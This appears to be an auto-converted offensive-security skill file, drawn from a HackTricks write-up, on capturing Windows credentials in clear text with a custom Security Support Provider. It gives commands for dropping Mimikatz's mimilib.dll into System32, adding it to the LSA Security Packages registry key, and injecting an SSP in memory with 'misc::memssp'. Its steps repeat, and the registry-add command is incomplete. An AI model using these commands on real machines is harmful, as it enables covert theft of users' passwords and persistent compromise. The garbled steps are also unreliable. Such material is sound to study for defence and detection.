---
id: challenge-custom-ssp-87f30f
name: Custom SSP
description: Learn what is a SSP (Security Support Provider) here.\ You can create you own SSP to capture in clear text the credentials used to access the machine.
category: misc
triggers: [custom ssp, general, unknown, custom, ssp]
tools: [file]
artifacts: [.log]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-202c53a3b174
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Custom SSP

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-202c53a3b174.json` (`TECH-19EC38416C88639C`)
**Source validation:** `imported`

## When to use

- Custom SSP
- general
- Unknown

## Steps

### 1. Mimilib

You can use the mimilib.dll binary provided by Mimikatz. This will log inside a file all the credentials in clear text.\ Drop the dll in C:\Windows\System32\\ Get a list existing LSA Security Packages: {% code title="attacker@target" %} Add mimilib.dll to the Security Support Provider list (Security Packages): And after a reboot all credentials can be found in clear text in C:\Windows\System32\kiwissp.log

```bash
PS C:\> reg query hklm\system\currentcontrolset\control\lsa\ /v "Security Packages"

HKEY_LOCAL_MACHINE\system\currentcontrolset\control\lsa
    Security Packages    REG_MULTI_SZ    kerberos\0msv1_0\0schannel\0wdigest\0tspkg\0pku2u
```

### 2. Mimilib (command 2)

You can use the mimilib.dll binary provided by Mimikatz. This will log inside a file all the credentials in clear text.\ Drop the dll in C:\Windows\System32\\ Get a list existing LSA Security Packages: {% code title="attacker@target" %} Add mimilib.dll to the Security Support Provider list (Security Packages): And after a reboot all credentials can be found in clear text in C:\Windows\System32\kiwissp.log

```bash
reg add "hklm\system\currentcontrolset\control\lsa\" /v "Security Packages"
```

### 3. In memory

You can also inject this in memory directly using Mimikatz (notice that it could be a little bit unstable/not working): This won't survive reboots.

```bash
privilege::debug
misc::memssp
```

## Placeholders to review

`HKEY_LOCAL_MACHINE`, `REG_MULTI_SZ`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
